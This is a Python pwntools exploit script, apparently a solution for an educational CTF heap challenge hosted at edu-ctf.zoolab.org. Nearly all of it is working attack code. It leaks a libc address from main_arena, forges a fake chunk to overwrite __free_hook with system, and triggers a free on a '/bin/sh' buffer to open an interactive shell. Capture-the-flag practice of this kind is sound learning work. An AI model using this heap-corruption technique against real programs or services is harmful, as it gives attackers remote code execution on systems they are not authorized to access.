from pwn import *
from struct import pack
import sys
context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']

r = remote('edu-ctf.zoolab.org',10008)


def ABCstruct(r):
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ',"0")
    r.sendlineafter('> ','A'*8)
    r.sendlineafter('> ','0'*8)#send pd
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ',"0")
    r.sendlineafter('> ',str(int(0x418)))
    r.sendline("A")
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ','B'*8)
    r.sendlineafter('> ','0'*8)
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ',str(int(0x18)))
    r.sendline("B")
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ','C'*8)
    r.sendlineafter('> ','0'*8)

def leak(r):
    r.sendlineafter('> ',"3")
    r.sendlineafter('> ',"0")
    r.sendlineafter('> ',"4")
    r.recvuntil('data: ')
    lib = u64(r.recv(6).ljust(8,b'\x00')) - 0x1ecbe0
    print("main_arena : ",hex(lib))
    freehook = lib + 0x1eee48
    sys = lib + 0x52290
    return freehook,sys






def fake_chunk(r,freehook,sys):    #fake chunk overflow object "data"
    fake_chunk = flat(
        0,           0x21,
        b'CCCCCCCC', b'CCCCCCCC',
        b'00000000', b'00000000',#add  pd
        freehook,
    )
    data = b'/bin/sh\x00'.ljust(0x10, b'B')
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ',"1")
    r.sendlineafter('> ',str(int(0x48)))#0x38
    r.sendline(data + fake_chunk)
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ',"2")
    r.sendlineafter('> ',str(int(0x8)))
    r.sendline(p64(sys))
    
def get_shell(r):
    r.sendlineafter('> ',"3")
    r.sendlineafter('> ',"1")


ABCstruct(r)
freehook,sys=leak(r)
fake_chunk(r,freehook,sys)
get_shell(r)
r.interactive()



r.interactive()

